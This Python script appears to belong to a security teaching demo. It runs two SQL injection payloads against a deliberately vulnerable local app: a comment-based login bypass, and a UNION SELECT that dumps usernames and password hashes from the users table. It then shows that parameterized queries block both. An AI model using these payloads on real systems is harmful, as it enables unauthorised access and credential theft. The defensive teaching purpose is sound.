"""attack_sqli.py - SQL injection against the login form and the transaction search.

Demonstrates (vulnerable, :5000): user input is pasted into SQL text, so
  1. the username  admin' --  comments out the password check (login bypass), and
  2. a UNION payload in the search box makes the database return the users table
     (password hashes) inside the transaction list.
Defense (secure, :5001): parameterized queries. The same text is sent as data, so it is
  just a username that does not exist and a search term that matches nothing. (The
  login attempt limit may also answer first if you rerun this many times in a row.)

Only the two documented payloads from DEMO.md are used. Nothing is modified.
"""

import re

from cli import Result
from cli import TargetError
from cli import demo_login
from cli import form_post
from cli import main_guard
from cli import preflight
from scope import ScopedSession
from scope import base_url

NAME = "SQL injection"
LOGIN_PAYLOAD = (
    "admin' --"  # trailing "--" turns the rest of the query into a comment
)
SEARCH_PAYLOAD = (
    "x' UNION SELECT id, '-', username, role, 0, password_hash FROM users-- "
)
SHA256_HEX = re.compile(
    r"\b[0-9a-f]{64}\b"
)  # the vulnerable app stores unsalted SHA-256


def attack_login(mode):
    """Try the login bypass. Returns (bypassed, evidence line, defense note)."""
    session = ScopedSession()
    reply = form_post(
        session, mode, "/login", username=LOGIN_PAYLOAD, password="x"
    )
    if reply.status_code == 302:
        admin_page = session.get(
            base_url(mode) + "/admin/customers"
        ).status_code
        who = "an admin session" if admin_page == 200 else "a logged-in session"
        return (
            True,
            f"login with {LOGIN_PAYLOAD!r} and a wrong password gave {who}",
            "",
        )
    if reply.status_code == 429:
        return (
            False,
            "login answered HTTP 429 (too many failed attempts)",
            "login attempt limit",
        )
    return (
        False,
        f"login with {LOGIN_PAYLOAD!r} was refused (HTTP {reply.status_code})",
        "parameterized query (payload treated as a username that does not exist)",
    )


def attack_search(mode):
    """Try the UNION payload as alice. Returns (dumped, evidence lines, defense note)."""
    session = ScopedSession()
    if not demo_login(session, mode, "alice"):
        raise TargetError(
            "cannot log in as demo user alice; restart the containers to reset the data"
        )
    url = base_url(mode) + "/transactions"
    control = session.get(url, params={"q": "Lunch"}).text.count("Receipt #")
    reply = session.get(url, params={"q": SEARCH_PAYLOAD})
    hashes = sorted(set(SHA256_HEX.findall(reply.text)))
    evidence = [
        f"control search 'Lunch' returned {control} row(s), so the search page works"
    ]
    if hashes:
        evidence.append(
            f"UNION search returned {len(hashes)} password hashes, e.g. {hashes[0][:12]}..."
        )
        return True, evidence, ""
    evidence.append(
        f"UNION search returned no password hashes (HTTP {reply.status_code})"
    )
    return (
        False,
        evidence,
        "parameterized query (payload treated as plain search text)",
    )


def run(mode):
    preflight(ScopedSession(), mode)
    bypassed, login_line, login_defense = attack_login(mode)
    dumped, search_lines, search_defense = attack_search(mode)
    evidence = [login_line] + search_lines
    exploited = bypassed or dumped
    defense = ""
    if not exploited:
        defense = "blocked by " + " and ".join(
            dict.fromkeys([login_defense, search_defense])
        )
    return Result(NAME, mode, exploited, evidence, defense)


if __name__ == "__main__":
    main_guard(
        "attack_sqli.py",
        "SQL injection demo (login bypass and search data dump)",
        run,
    )
